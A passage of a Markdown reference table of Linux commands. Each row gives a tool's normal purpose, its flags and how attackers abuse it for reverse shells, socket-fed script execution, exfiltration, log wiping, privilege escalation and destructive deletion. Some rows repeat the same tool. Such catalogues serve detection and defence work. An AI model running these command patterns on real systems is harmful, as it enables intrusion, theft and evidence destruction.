| fuser | Identify/kill processes using files/sockets | `-k 4444/tcp -v -u -n tcp 80` | `fuser -k` kills processes holding a port (kills EDR/AV or competing service), useful during firewall/filter manipulation |
| gcc | C compiler | `-o /tmp/.x`<br>`-z execstack`<br>`-static`<br>`-s`<br>`-shared` | Compiles attacker C on-host (nothing malicious in transit), `-z execstack` disables NX, `-static -s` portable stripped ELF |
| gdbus | GVariant D-Bus client | `gdbus call --system --dest <Place Holder> --method <Place Holder>`<br>`introspect` | Same as dbus-send with easier syntax, start services, introspect daemons, trigger polkit/auth methods |
| gem | Ruby package installer | `gem install evil.gem`<br>`--user-install`<br>`sources --add URL` | Malicious gems with post-install hooks, attacker gem server, typosquatting |
| getent | Query NSS databases (passwd/shadow/group/hosts) | `getent passwd <name>`<br>`getent shadow <name>`<br>`getent group` | Validate usernames before password spraying, dump account inventory |
| git | Source control client | `-c core.sshCommand=<Place Holder>`<br>`-c core.hooksPath=<Place Holder>`<br>`clone --recurse-submodules`<br>`config credential.helper store`<br>`--exec-path=DIR` | `-c` per-command config swaps SSH binary / hooks dir, hooks run on checkout, store helper writes plaintext creds to `~/.git-credentials` |
| gpasswd | Manage group membership/password | `gpasswd -a <user> <grp>`<br>`-A <user>`<br>`-M <list>`<br>`-R`<br>`-d` | Add attacker to sudo/docker/wheel groups without `usermod` |
| gpg / gpg2 | File encryption/signing (GnuPG) | `-c --cipher-algo AES256 --symmetric -o out.gpg -r -e -a --batch --passphrase-file -d -z --pinentry-mode loopback` | Ransomware-style symmetric file encryption `-c`/`--symmetric`, `-e -r` exfil encryption, `--batch --passphrase-file` non-interactive = scripted mass encryption, `-d` decrypt staging |
| grep | Regex text search | `-r`<br>`-R`<br>`-i`<br>`-E`<br>`-l`<br>`-o`<br>`-P` | Credential/secret hunting across `/etc /home /opt /var/www`, SSH-key & API-token discovery, `-o` extracts clean match strings for exfil |
| groupadd | Create a group | `groupadd -g 0 <name>`<br>`-r` | Group with root GID grants root-ownership rights to members |
| groupmod | Modify a group | `groupmod -o -g 0 <name>`<br>`groupmod -n <new> <old>` | Retarget group to GID 0, rename groups to confuse audit trails |
| groups | Print group memberships | `groups <user>`<br>`groups` | Enumerate who sits in sudo/wheel/docker, maps privilege-escalation paths |
| gunzip | Decompress | `gunzip -c file.gz` | Decompress to stdout without touching disk (no artifacts) |
| gzip | Compress files | `-c`<br>`-d`<br>`-9`<br>`gzip -c x \| base64` | Compress payloads/logs pre-exfil, `gzip -dc \| sh` executes downloaded archives |
| gzip | Compress files | `gzip -9 -c file`<br>`gzip -k file` | Compress staged/exfiltrated data, `-k` keeps the original |
| head | Print first N lines/bytes | `-n`<br>`-c` | Read head of `/etc/shadow`, configs, or raw devices (root) before exfil |
| hexdump | Hex dump (`bsdmainutils`, native) | `hexdump -C -v file` | Inspect binaries, carve hidden data, `-v` disables duplicate-line folding |
| history | Show / manipulate command history | `history -c`<br>`history -d N`<br>`history -w`<br>`history -r /tmp/fake_hist` | Wipes or forges `.bash_history`, `-w`+`-r` plants decoy history, erases the primary Linux forensic timeline |
| host | DNS lookup (BIND) | `-T -p 5353 -t TXT -a -v -4 -6` | DNS-tunnel beacon queries, `-T` TCP mode, unusual types (`-t TXT`) |
| hostname | Show/set hostname (temporary) | `hostname <newname>`<br>`hostname -F <file>`<br>`hostname -I` | Rename host to blend in or break SIEM log correlation, IP inventory |
| hostnamectl | Set persistent hostname/system metadata | `hostnamectl set-hostname <name>`<br>`set-chassis`<br>`set-deployment` | Persistent rename surviving reboot, hides host identity in dashboards |
| id | Print real/effective UID/GID | `id`<br>`id <user>`<br>`id -u` | Instant confirmation of root after privilege escalation, user existence checks |
| ifconfig (legacy, net-tools) | Legacy interface config | `eth0 up hw ether 00:11:22:33:44:55 down inet add 10.0.0.5 netmask 255.0.0.0` | MAC spoofing via `hw ether` (evasion/impersonation), interface up/down for disruption, deprecated, its presence in a session suggests legacy tooling or scripted abuse |
| insmod | Insert one module manually | `-f`<br>`-k`<br>`-p` | Direct `.ko` load bypassing modprobe dep checks, `-f` skips version/vermagic match |
| install | Copy files with ownership/mode | `install -m 4755 /tmp/x /usr/local/bin/y`<br>`install -D -m 0777 -o root` | Drop binaries under misleading names with SUID/world-writable perms |
| ip | Full network interface/route management | `link set eth0 down addr add 10.10.10.10/8 dev eth0 addr del route add default via 10.10.10.1 route del <Place Holder> route add <subnet> via <gw> dev tun0 neigh (ARP) ip addr flush dev eth0` | Interface/route manipulation to redirect traffic through attacker gateway or VPN tunnel, `addr add` rogue IP, `link down` for DoS/evasion, `route add` via attacker host = full traffic capture (MITM) |
| iptables | Netfilter ruleset management | `-A INPUT -j DROP -p tcp -s <ip> -A OUTPUT -j REJECT -I INPUT 1 -j DROP -L -n -v -F -X -Z -P INPUT DROP -A INPUT -i lo -j ACCEPT -m comment --comment "x"` | `-F`/`-X` flush = mass rule removal (defense evasion, often just before/after implant drop), `-A/-I -j DROP` blocking EDR/AV traffic or telemetry, whitelisting C2 IPs (`-s <c2> -j ACCEPT`), rule inspection `-L -n -v` for recon, evidence laundering via `-Z` counters |
| iptables-restore | Load ruleset from file | `iptables-restore < /tmp/.rules` | Applies pre-built attacker ruleset wholesale, fast, one-shot firewall reconfiguration/blocking |
| iptables-save | Dump ruleset to stdout/file | `iptables-save > /tmp/.rules iptables-save` | Copies ruleset for recon (understands exfil/AV-block rules) or for transfer to other hosts (lateral staging) |
| journalctl | Read systemd journal | `--rotate`<br>`--vacuum-time=`<br>`--vacuum-size=`<br>`-p 3`<br>`-u <unit>` | Purge forensic logs, check whether implant activity was logged |
| kexec | Load/exec new kernel in memory | `-l <vmlinuz> --initrd= --command-line=`<br>`-e`<br>`-p` | Boot custom/backdoored kernel without touching bootloader, runtime persistence/evasion |
| kill (builtin) | Send a signal to a process | `kill -9 PID`<br>`kill -9 -1`<br>`kill -STOP PID` | Terminates EDR/AV/monitoring agents, `-9 -1` kills every process the user can signal (DoS), orphan payloads after killing parents |
| last | Show login history from wtmp | `last -f <file>`<br>`-i`<br>`-x` | Recon of admin logon times/IPs, reads forged wtmp to mislead hunters |
| lastb | Show failed logins from btmp | `lastb -f <file>`<br>`lastb -i` | See whether own brute-force attempts were recorded, verify btmp was cleared |
| lastcomm | List executed commands from process accounting | `lastcomm <user>`<br>`lastcomm -f <file>` | Check whether command accounting is enabled before operating (optional `acct` package) |
| lastlog | Show last login per user from /var/log/lastlog (deprecated in util-linux) | `lastlog`<br>`lastlog -u <user>`<br>`lastlog -t <days>` | Account recon, identify active/admin users |
| ld | Linker | `-o out`<br>`-T script`<br>`-shared`<br>`--dynamic-linker` | Links staged `.o` files into an executable, attacker `-T` linker script controls layout/segments |
| ln | Create hard/symbolic links | `ln -s /etc/shadow <Place Holder>`<br>`-sf`<br>`/etc/passwd`<br>`/proc/kcore`<br>`/dev/mem`<br>`/var/log/<Place Holder>`<br>`/root/.ssh/authorized_keys` | Symlink to creds for easy read, bypass protected-path checks, symlink races for file overwrite in webroot, watch/redirect logs |
| localectl | Set locale/keymap | `localectl set-locale <x>`<br>`set-keymap <x>` | Rare, locale tampering can break log parsing or i18n-dependent checks |
| logger | Write to syslog from scripts | `logger -t su -p auth.notice "<Place Holder>"`<br>`logger -n <ip> -P 514 -d <data>` | Log injection to mislead SOC, probe UDP 514 (C2/log sink test) |
| loginctl | Manage login sessions, users, linger | `loginctl enable-linger <user>`<br>`list-sessions`<br>`terminate-session`<br>`terminate-user` | Keep user services alive for persistence, kill sessions, session recon |
| loginctl | Manage systemd login sessions | `loginctl list-sessions`<br>`loginctl session-status <id>`<br>`loginctl terminate-session <id>`<br>`loginctl unlock-sessions` | Session recon, terminate responders'/users' sessions to disrupt response |
| logrotate | Rotate/compress logs daily via cron | `/etc/logrotate.d/*`<br>`postrotate`<br>`prerotate`<br>`create 0666`<br>`logrotate --force` | Root code exec piggybacking on rotation, weaken log permissions |
| losetup | Manage loop devices | `-f`<br>`-o <offset>`<br>`-r`<br>`-P`<br>`-j <file>` | Attach attacker image (`losetup -f img` + mount), `-o` offset mounts data hidden in slack/end-of-disk, legacy `-e` (encrypt) removed, obsolete |
| ls | List directory contents | `-la`<br>`-R`<br>`-a`<br>`/root`<br>`/etc`<br>`/var/log`<br>`/tmp`<br>`.ssh` | Inventory files, spot hidden droppers/keys, verify persistence survived reboot |
| ls | List directory contents | `-a`<br>`-la`<br>`-R`<br>`-i` | Directory/credential-file discovery, `-R` mass-enumerates webroots, backups, shares, `-i` maps inodes for hardlink tricks |
| lsattr | List ext2/3/4 file attributes | `-a`<br>`-R`<br>`-d` | Check which files carry immutable/append flags, either as chattr targets or to verify one's own chattr stuck, signals anti-forensics awareness |
| lsattr | List file attributes | `-R`<br>`-a`<br>`-d` | Sweep for `+i`/`+a` implants, verify planted files' stealth |
| lsblk | List block devices | `-f`<br>`-o <cols>`<br>`-a`<br>`-S` | Recon: disks, removable media, hidden partitions, encrypted volumes |
| lscpu | CPU info | `-e`<br>`-p`<br>`-J` | Count cores to size cracking/parallel workloads |
| lsmod | List loaded modules (/proc/modules) | None | Recon: confirm kernel rootkit/implant loaded, enumerate modules to unload |
| lsof (third-party) | List open files/sockets | `-i -i :4444 -p PID -u user -n -P -iTCP -iUDP` | Enumerates open sockets per process/PID, the standard "what is the backdoor doing" recon, `-n -P` no DNS/port-name resolution (evasion), reveals exfil file handles |
| lspci | List PCI devices | `-nn`<br>`-k`<br>`-v` | Find GPU for hashcat, identify NICs/DMA-capable hardware |
| lsusb | List USB devices | `-v`<br>`-t`<br>`-d <vid:pid>`<br>`-s <bus:dev>` | Find removable storage for exfil, spot injected HID/keyloggers |
| make | Build automation | `-f /tmp/evil.mk`<br>`-C /tmp`<br>`-s` | Runs Makefile recipes via `/bin/sh` from an attacker tree, `-f` non-project file |
| md5sum | Compute MD5 checksums | `md5sum <binary>` | Verify dropped payload integrity/hash-match before execution, fingerprint host binaries during lateral movement |
| md5sum | MD5 digest | `md5sum file`<br>`md5sum -c sums` | Verify dropped-payload integrity, compare stolen files |
| mkdir | Create directories | `-p`<br>`/tmp/.`<br>`/dev/shm/.`<br>`/var/tmp/<Place Holder>` | Build hidden staging dirs that mimic legit names (`X11-unix`, kernel-style names), prep webroot dirs |
| mkdir | Create directories | `-p`<br>`.x`<br>`/dev/shm/`<br>`/tmp/<Place Holder>/` | Staging dirs for dropped tools/data, dot-prefixed names dodge visual review |
| mkfifo | Create named pipe (FIFO) for IPC | `mkfifo -m 777 /tmp/.f`<br>`/tmp/.x`<br>`/dev/shm/f` | FIFO wired to `sh -i` + `nc` = bidirectional interactive reverse shell, tmpfs/`/dev/shm` path evades disk forensics |
| mkfs.* | Create filesystem (mkfs.ext4, mkfs.xfs, etc.) | `-F`<br>`-f`<br>`-q`<br>`-L`<br>`-U`<br>`-O` | Format partition to wipe data or prep hidden volume, `-q` suppresses output/logging |
| mknod | Create FIFO/char/block device nodes | `mknod /tmp/x p`<br>`mknod /dev/sda b 8 0`<br>`mknod /tmp/f c 1 3` | `p` type = same FIFO-shell channel as mkfifo, as root, raw block node reads raw disk (dump `/etc/shadow`, containers, deleted data) bypassing file-level audit |
| mkswap | Set up swap filesystem | `-f`<br>`-L`<br>`-U`<br>`-p` | Create attacker swap file/partition for data parking |
| mktemp | Create unique temp file/dir | `-d`<br>`-p DIR` | Scratch space for payloads in `/tmp`/`/dev/shm` (tmpfs = no disk artifact), `-p` places it near legit app dirs |
| modinfo | Show module metadata | `-F <field>`<br>`-n`<br>`-b <dir>` | Recon: license field flags kernel taint (rootkit stealth), locate module path for swap |
| modprobe | Load/remove modules w/ deps | `-f`<br>`-r`<br>`-n`<br>`-C <cfg>`<br>`-d <dir>` | Load implant module, `-d`/`-C` redirect lookups to attacker dirs, `install evil <cmd>` conf directive = command exec on module trigger |
| mount | Attach filesystems | `-o loop,bind,remount,exec,rw`<br>`--bind`<br>`--make-rshared`<br>`-n`<br>`-t <type>` | Bind-mount to read/tamper hidden data, `remount,exec` on noexec mounts, loop-mount attacker image, remount `/` rw to alter evidence, cgroup/proc mounts in escapes |
| mv | Move/rename files | `mv -f`<br>`/tmp` | Hide logs by relocation (no deletion alert), masquerade malware names, relocate tools post-exploit |
| mv | Move / rename files | `mv /tmp/x /usr/bin/sshd-fix`<br>`mv file .hidden`<br>`-f`<br>`-T` | Masquerading: rename dropped binary to a legit-looking name, relocate evidence/logs, `-T` clobbers target file in place |
| nc / netcat (third-party, netcat-openbsd & traditional variants ship on most distros) | Raw TCP/UDP read/write, port scans, banner grab | `-e /bin/sh -c "sh -i" -l -p -n -z -w -v -u -k -d -L --send-only --ssl` | Bind (`-l -p` + `-e`) and reverse (`-c/-e`) shells, `-z` silent port scan, `-n` disables DNS (evasion), `-k` keeps listening for repeat sessions, `-L` auto-relaunch persist. Note: `-e` is OpenBSD/traditional-netcat only, NOT on macOS, `-L` is traditional-netcat only, `--ssl`/`--send-only` are ncat-only |
| ncat (third-party, nmap) | Enhanced netcat: TLS, proxying, sockets | `--sh-exec "cmd" -e -l -p --ssl --ssl-cert --ssl-key --proxy --proxy-type socks5 --allow --chat --keep-open -w` | Reverse/bind shells over TLS (`--ssl`) to evade detection, SOCKS proxy pivoting, `--allow` restricts accept to C2 IP, `-e`/`--sh-exec` command exec, persist via `--keep-open` |
| netstat (legacy, net-tools) | Legacy network statistics | `-anpt -anupt -antlp -ap -tlnp -rn` | Pure recon (info-gathering flag combos aren't malicious per se but enumerate connections, listeners, routes, used before and after pivot), legacy tool, audit rules may miss it |
| newusers | Bulk-create accounts from a file | `newusers /tmp/users.txt`<br>`name:pass:uid:gid:<Place Holder>` | Mass-provision many backdoor accounts in one command |
| nft | Modern netfilter (nftables) | `add table inet x add chain inet x y { type filter hook output priority 0; } add rule inet x y drop ip saddr <c2> flush ruleset list ruleset add element` | Same as iptables abuse via nftables, `flush ruleset` wipes all rules, rule injection to whitelist attacker IP or block telemetry, `list ruleset` recon |
| nice | Adjust scheduling priority | `nice -n 19 cmd` | Throttle miners/bruteforcers below CPU-monitoring radar |
| nmcli | NetworkManager CLI (connections, devices) | `connection up id <ssid> -a wifi connect <ssid> password <pw> device wifi connect <Place Holder> password <Place Holder> device show ip address add/del dev eth0` | `wifi connect` with password = rogue Wi-Fi/evil-twin join or scanning nearby SSIDs (network recon), `ip address add/del` interface changes, `connection up` to attacker-managed connection, `general permissions` checks |
| node (third-party) | JS runtime (not stock Linux) | `-e 'code'`<br>`-p` | `-e` net/socket reverse shells, many Linux rootkits bundle node payloads |
| nohup | Run immune to hangup signal | `nohup ./x.sh >/dev/null 2>&1 &` | Survive logout, suppress output of backgrounded malware |
| nsenter | Enter another process's namespaces (`util-linux`, native) | `nsenter -t 1 -m -u -i -n -p sh`<br>`nsenter -t 1 -a bash` | Enter host/init namespaces, container escape, parent=PID1 laundering |
| nsenter | Enter existing process namespaces | `-t <pid>`<br>`-a`<br>`-m -n -p -U`<br>`-r <dir>`<br>`-S <uid>` | `nsenter -t 1 -a` jumps container -> host namespaces (escape), `-r`/`-S` set root/uid inside target ns |
| nslookup | DNS lookup (legacy wrapper) | `-server=8.8.8.8 -port=5353 -type=TXT -query=TXT` | Same DNS-tunnel pattern, legacy tool often whitelisted/ignored in audit rules |
| od | Octal/hex byte dump | `od -A x -t x1z file` | Byte-exact dump of binaries or forensic artifacts |
| openssl | TLS/SHA/crypto toolkit, s_client | `s_client -connect host:port -quiet -ssl3 -tls1 -no_ign_eof -ign_eof -servername s_client -starttls smtp -k/-nossl`<br>`enc -aes-256-cbc -a -pbkdf2 -k pass -in file -out /tmp/.x`<br>`req -x509 -newkey rsa:2048 -nodes -subj "/CN=<Place Holder>" -keyout -out`<br>`genrsa -aes256 -out key.pem` | `s_client -connect` to C2 as raw TLS channel (encrypted C2/exfil that IDS can't read), `enc -a` base64+encrypt = staged payload/ransomware file, `req -nodes` = unencrypted key in cert abuse (fake TLS server for MITM), large `enc` operations correlate with encryption (e.g., ransomware) |
| pam_tally2 | Legacy counter tool (deprecated in PAM ≥ 1.4, removed on newer distros, use `faillock`) | `pam_tally2 --user <u> --reset`<br>`-u <u> -r`<br>`-f <file>` | Same: clear failed-login counters to hide brute force |
| parted | Partition editor | `-s`<br>`-m`<br>`-a <align>`<br>`-j` | Scripted `rm`/`mkpart`, carve hidden partition or wipe in one command |
| passwd | Change a user's password | `passwd -d <user>`<br>`-l`<br>`-u`<br>`-e`<br>`--stdin` | Take over accounts, disable passwords, scripted mass changes |
| perl | Scripting, text processing | `-e 'code'`<br>`-ne`<br>`-pe`<br>`-M Module`<br>`-i` | `-e` one-liners run code with no script file, `-MIO::Socket::INET` reverse/bind shells, `-i` rewrites files (log/config tamper) |
| php | Web/CLI scripting | `-r 'code'`<br>`-a`<br>`-S host:port`<br>`-d ini=val`<br>`-n` | `-r` CLI code exec / reverse shell, `-S` serves any dir (payload/web-shell host), `-d` overrides php.ini (`allow_url_include=1`, empty `disable_functions`) |
| ping | ICMP reachability test | `-p pattern -s 64 -c -i -f -q -W` | ICMP tunneling/exfil in payload (`-p` hex pattern, `-s` oversized, `-f` flood), recon for host discovery, `-c` limited count hides scans, source routing not available on modern Linux |
| ping | ICMP reachability (see Remote Access) | `-p -s -c -i -f -q -W -n` | host discovery, ICMP tunnel/exfil, flood |
| pip3 | Python package installer | `install --index-url URL`<br>`--extra-index-url URL`<br>`--user`<br>`-r req.txt`<br>`--target DIR` | Redirect to attacker index (supply chain), wheels/sdists execute `setup.py` at install time, typosquats (`requests` vs `requsts`) |
| pkexec | Run commands as another user via polkit (third-party: `polkit` package) | `pkexec --user <u> <cmd>`<br>`PKEXEC_UID=0` | Local root exploit or policy-bypass execution |
| printf (builtin, bash/zsh/dash) | Format and print text | `printf '\143\141\164'`<br>`printf '%b' '\x63\x61\x74'`<br>`printf <Place Holder> \| sh` | Builds command strings without spaces/plain letters, defeating naive signature/egrep detection |
| python2 (legacy) | Older interpreter (removed from most distros) | `-c 'code'` | Same abuse as python3, its presence on a modern box is itself an anomaly |
| python3 | System scripting, automation | `-c 'code'`<br>`-m module`<br>`-I`<br>`-B` | `-c` inline reverse shell, `-m http.server` serves/exfils files, `-m pip` re-install chains, `-B` skips bytecode artifacts (anti-forensics) |
| read | Read a line from stdin into a variable | `read -s -p "Password: " pw`<br>`read < /dev/tcp/H/P`<br>`read -u 3`<br>`while read l; do eval "$l"; done < file` | `-s` silently captures victim-typed creds in scripted backdoors/phishing prompts, reads commands from a C2 socket and executes them |
| renice | Alter running process priority (`util-linux`, native) | `renice 19 -p <pid>`<br>`renice -n -20` | Deprioritize EDR/monitoring processes (negative needs root) |
| resolvectl (systemd-resolved) | Manage systemd-resolved DNS | `flush-caches dnssec dns status query` | Tampering with DNS settings to point victim at attacker resolver, `dnssec off` / `set-dns` redirection, `query` manual lookups that may not appear in normal resolver logs |
| rm | Delete files | `-rf`<br>`--no-preserve-root`<br>`/`<br>`/var/log/*`<br>`/etc/cron*`<br>`~/.bash_history`<br>`-f` | Wipe logs/history/cron artifacts, destructive sabotage, deny forensics |
| rm | Delete files/directories | `-rf`<br>`-f`<br>`rm -rf /var/log/`<br>`rm -f ~/.bash_history` | Wipe logs, tools, history, persistence keys in one shot, `-f` suppresses errors inside loops |
| rmmod | Unload a module | `-f`<br>`-w` | Unload security/AV/audit-support modules to blind monitoring |
| route (legacy, net-tools) | Show/manipulate routing table | `route add -host 1.2.3.4 gw <attacker> route add default gw <attacker> route del <Place Holder>` | Persistent route redirection through attacker gateway, nonstandard default route (traffic pivot) |
| rpm | Low-level RPM installer | `-i`<br>`-Uvh --force --nodeps`<br>`--noscripts`<br>`--prefix` | `-Uvh` runs `%pre`/`%post` scriptlets as root, `--force --nodeps` defeat checks, `--noscripts` skips scriptlets (defender forensics flag) |
| rsync | Incremental file sync (local/remote) | `-e "ssh -p 4444" -a -z -q --partial --bwlimit --delete -R --exclude -P --daemon --config= --port= --blocking-io` | Bulk exfil of many files with compression `-z` and quiet `-q`, custom `-e` transport (e.g., over nonstandard SSH port), `--daemon` opens unauthenticated rsync service, `--delete` destructive |
| ruby | Scripting language | `-e 'code'`<br>`-r lib` | `-e 'exec "/bin/sh"'`, `-rsocket -e` reverse shell, no file = argv-only payload |
| scp | Copy files over SSH | `-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -P -C -q -r -i key -F config -O` | Stealthy file exfil/staging over SSH (blends with legit traffic), custom SSH config abuse, `-P` nonstandard port evades egress filters |
| screen | Detached terminal multiplexer | `screen -dmS name cmd`<br>`-x`<br>`-D -R`<br>`-S` | Detached persistent shell survives logout, `-x` joins a shared/attacker session, hides long-running reverse shell under a service-like name |
| script | Record a terminal session (`util-linux`, native) | `script -q -c 'bash -i' /dev/null` | PTY for interactive shells post-exploitation, session recording |
| sed | Stream editor, in-place editing | `-i`<br>`-i.bak`<br>`-n 'addr p'`<br>`-e` | `-i` rewrites logs to erase attacker lines, inject/alter `/etc/shadow`, hosts, ssh config, read files without `cat` |
| sed (GNU) | Stream editor | `s/pat/rep/e`<br>`-i` | GNU `e` flag runs the replacement as a command, `-i` rewrites files in place (configs, logs, shell profiles) |
| service | Start/stop SysV-style services (on systemd maps to systemctl) | `service <name> start\|restart`<br>`service <name> stop`<br>`service --status-all` | Run malware as a service, kill EDR agents, enumerate services |
| set (bash) | Set shell options / positional parameters | `set +o history`<br>`set -x`<br>`set -e`<br>`set +e`<br>`set -- $INPUT` | `+o history` disables history logging (persistent anti-forensics), `-x` trace in payload debugging, `set --` re-splits attacker-controlled strings → injection |
| setopt (zsh) | Set zsh options (zsh analogue of `set`) | `setopt HIST_IGNORE_SPACE`<br>`unset HISTFILE`<br>`setopt NO_SHARE_HISTORY` | Leading-space commands never recorded, disables zsh history file (same evasion, zsh syntax) |
| setsid | Run in a new session (`util-linux`, native) | `setsid -f bash -c '<Place Holder>'` | Detach from session/controlling TTY, immune to job control, survives session kill |
| sftp | Interactive file transfer over SSH | `-o StrictHostKeyChecking=no -P -b batchfile -R -i key -C -r` | Exfil/staging over SSH, batch mode `-b` = scripted non-interactive transfer, nonstandard `-P` port |
| sha1sum | SHA-1 digest | `sha1sum -c sums` | Same |
| sha256sum | Compute SHA-256 checksums | `sha256sum <binary>` | Same as md5sum with stronger hash, check tool version parity across hosts |
| sha256sum | SHA-256 digest | `sha256sum -c sums` | Same, typical payload-integrity pre-run check |
| sha512sum | SHA-512 digest | `sha512sum -c sums`<br>`b2sum` | Same |
| shopt | Toggle optional bash behaviors | `shopt -s extglob`<br>`shopt -s expand_aliases` | `extglob` enables destructive `rm -rf !(keep)` patterns, `expand_aliases` reactivates alias tricks in non-interactive scripts |
| shred | Overwrite file contents before deletion (coreutils, absent on macOS) | `-u`<br>`-z`<br>`-n 5`<br>`-n 30`<br>`shred /dev/sd*` | Anti-forensic log/artifact destruction, whole-disk wipe. Ineffective on journaled FS/SSD (man page), its use signals deliberate anti-forensics |
| shred | Overwrite file contents (secure delete) | `-u`<br>`-n 7`<br>`-z` | Anti-forensic destruction of logs/evidence: multi-pass overwrite + zero-fill + unlink, files unrecoverable |
| shred | Overwrite + delete files | `-u`<br>`-z`<br>`-n <iters>`<br>`-f` | Permanent destruction of logs/scripts/artifacts, defeats file recovery |
| shuf | Random permutation | `shuf -n 1 file`<br>`shuf -e a b c`<br>`shuf -i 1-100` | Randomize target/user selection, non-deterministic malware behavior |
| shutdown | Power off / reboot host | `shutdown -r now`<br>`-h now`<br>`+1` | Disrupt operations, force reboot to drop implants or deny response |
| sleep | Pause execution N seconds | `sleep 60`<br>`sleep 999999` | Insert delays to defeat sandboxes/EDR timeouts, C2 jitter, keep cron-persistence loops alive |
| sleep | Delay | `sleep 3600`<br>`sleep infinity` | Time-based sandbox/AV evasion, scheduled execution delay |
| snap | Canonical app packaging (snapd) | `snap install --dangerous --devmode --classic evil.snap` | `--dangerous` installs an unasserted/unsigned snap, `--devmode`/`--classic` disable confinement (root-level escape) |
| socat (third-party) | Multipurpose bidirectional relay | `-d -d -v EXEC:system:,pty,stderr TCP:host:port,reuseaddr,forever,bind=,range=,retry SOCKS4A: PROXY: OPENSSL: TCP-LISTEN: -` | Reverse/bind shells via `EXEC:`/`SYSTEM:`, TLS-wrapped C2, port forwarding/pivoting, encrypted exfil, `TCP-LISTEN:`+`fork` relay hub, `-d -d -v` verbose shows its own config in logs (chicken/egg, the flags themselves aid ops) |
| sort | Sort lines of text | `-u`<br>`-t: -k3 -n` | Normalize collected passwd/shadow dumps, pipeline prep for exfil |
| sort | Sort lines | `sort -u`<br>`sort -t: -k3 -n /etc/passwd` | Dedupe/order harvested lists, locate UID 0 accounts |
| source / . (dot) | Run commands from a file in the current shell (no new process) | `source /tmp/p.sh`<br>`. /dev/shm/x`<br>`. /dev/tcp/10.0.0.1/4444`<br>`source ~/.bashrc`<br>`source /etc/profile.d/x.sh` | Loads staged scripts in-place, reads a script straight off a TCP socket (bash), rc-file modification = login persistence |
| split | Split file into fixed-size pieces | `-b 10M`<br>`-l`<br>`-d` | Chunk large stolen data to slip under DLP/size thresholds during exfil (parts `p.00`, `p.01`, etc.) |
| split | Split file into pieces | `split -b 100k secret.bin p_`<br>`split -l 500`<br>`-d` | Chunk archives for size-limited or IDS-evading transfer |
| ss | Modern socket statistics | `-tanp -tulpn -anp state established '( sport = :4444 or dport = :4444 )' -ltnp -o` | Reveals listening sockets and connections (port recon, detects backdoor listeners, identifies C2 beacons by unusual ports/peers) |
| ssh | Secure remote shell/exec | `-o ProxyCommand= -o ProxyJump= -N -R -L -D -W -f -F ~/.ssh/config -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout= -o PermitLocalCommand=yes -tt` | SSH tunnels (`-L` local, `-R` reverse, `-D` SOCKS) for pivoting/evasion, `-N` no commands = pure tunnel, `-W` forward stdio, custom `-F` config or known-hosts nulling (evasion), `ProxyJump` chaining, `PermitLocalCommand` executes on server |
| ssh-add | Load keys into ssh-agent | `-D -d -L -k -t -c` | Adds attacker key to agent for reuse (`-d`/`-D` removes legit keys), `-L` lists loaded public keys (key discovery), passphrase-less agent keys = instant credential reuse |
| ssh-agent | Holds private keys in memory | `-k -s -c -t` | Attacker can inject keys into a running agent (`ssh-add`), or kill agent (`-k`) to complicate forensics, `-t` changes lifetime |
| ssh-agent / ssh-add | (see Remote Access rows above) | `-L -d -D -k -t` | key discovery / agent injection / credential theft |
| ssh-keygen | Generate/manage SSH keys | `-f /home/user/.ssh/authorized_keys -y -p -t ed25519 -C -b -N "" -R host` | Creating new keys for persistence, `-y` extracts public key, `-p -N ""` strips passphrase, appending to `authorized_keys` via `-f` path abuse (key-based persistence) |
| ssh-keygen | (see Remote Access row above) | `-y -f authorized_keys -p -N "" -t ed25519 -o` | authorizing attacker pubkey, stripping passphrases, harvesting key material |
| sshd | SSH server daemon | `-d -p 2222 -o PermitRootLogin=yes -o AllowUsers= -o AuthorizedKeysFile= -o ListenAddress= -o PasswordAuthentication=yes -f custom_config` | Running attacker-controlled `sshd -d` on nonstandard port to keep access, `-d` debug mode = single foreground session, custom config relaxing auth, root login enabled |
| start-stop-daemon | Start/stop init daemons | `--start --exec /path --background --make-pidfile --chuid --chdir` | Launches attacker binary as a persistent background daemon under another user/cwd, daemon persistence |
| stat | Display file/fs metadata | `stat -c '%n %s %Y' TARGET`<br>`-f` | Bulk-metadata collection, check `/etc/shadow` perms before read, verify timestamps before/after tampering |
| stdbuf | Change stdio buffering | `stdbuf -o0 -e0 cmd`<br>`stdbuf -i0 sh -c '<Place Holder>'` | Unbuffered streaming of malware output, GTFOBins `run` vector |
| strace (third-party, ubiquitous) | Trace syscalls of a process | `-p <pid>`<br>`-e trace=read,write`<br>`-f`<br>`-o <file>`<br>`-s <n>`<br>`-c` | Attach to sshd/login/passwd to sniff plaintext creds, keylogging via read on input devices, works when `yama.ptrace_scope=0` |
| strings | Extract printable text from binaries | `strings -a -n 6 file`<br>`strings -e l` | Pull URLs, credentials, configs from binaries/raw memory (16-bit little-endian too) |
| su | Switch to another user | `su - <user>`<br>`su -c '<cmd>'`<br>`su -l <user>` | Escalate with stolen/known passwords, one-shot commands as root |
| sudo | Run a command as another user per policy | `sudo -u <user> <cmd>`<br>`sudo -u#0`<br>`-i`<br>`-s`<br>`-E`<br>`sudo env LD_PRELOAD=/tmp/x.so <cmd>`<br>`-l`<br>`sudo bash -c '<Place Holder>'` | Escalate to root/other users, library hijack via env, privilege recon |
| sudoedit | Edit files with sudo (`sudo -e`) | `sudoedit /etc/sudoers`<br>`SUDO_EDITOR=<malicious> sudoedit <file>` | Hook the editor env var to run arbitrary code as root, edit protected files |
| swapoff | Disable swap | `-a` | Stop paging so memory forensics misses content, teardown hidden swap |
| swapon | Enable swap | `-a`<br>`-p <pri>`<br>`-o <opts>` | Park/stage data on hidden swap file or partition |
| sysctl | Read/tune kernel parameters | `sysctl -w kernel.randomize_va_space=0`<br>`-w net.ipv4.ip_forward=1`<br>`-w kernel.core_pattern=<Place Holder>`<br>`sysctl -a` | Disable ASLR, enable routing for pivoting, dump kernel config |
| sysctl | Read/write kernel params | `-w`<br>`-p <file>`<br>`--system` | Disable ASLR/kptr (`kernel.randomize_va_space=0`, `kernel.kptr_restrict=0`), `kernel.yama.ptrace_scope=0`, `net.ipv4.ip_forward=1`, bulk-apply via attacker file |
| systemctl | Manage systemd units, targets, power state | `enable`<br>`enable --now`<br>`link`<br>`edit`<br>`mask`<br>`set-default`<br>`isolate`<br>`kill --signal=`<br>`reboot`<br>`poweroff` | Boot persistence via unit symlinks/drop-ins, disable AV units, kill/reboot hosts, inventory enabled units |
| systemd-ask-password | Prompt for passphrases at boot/login | `systemd-ask-password 'Enter root password:'` | Phish root/operator credentials at the terminal |
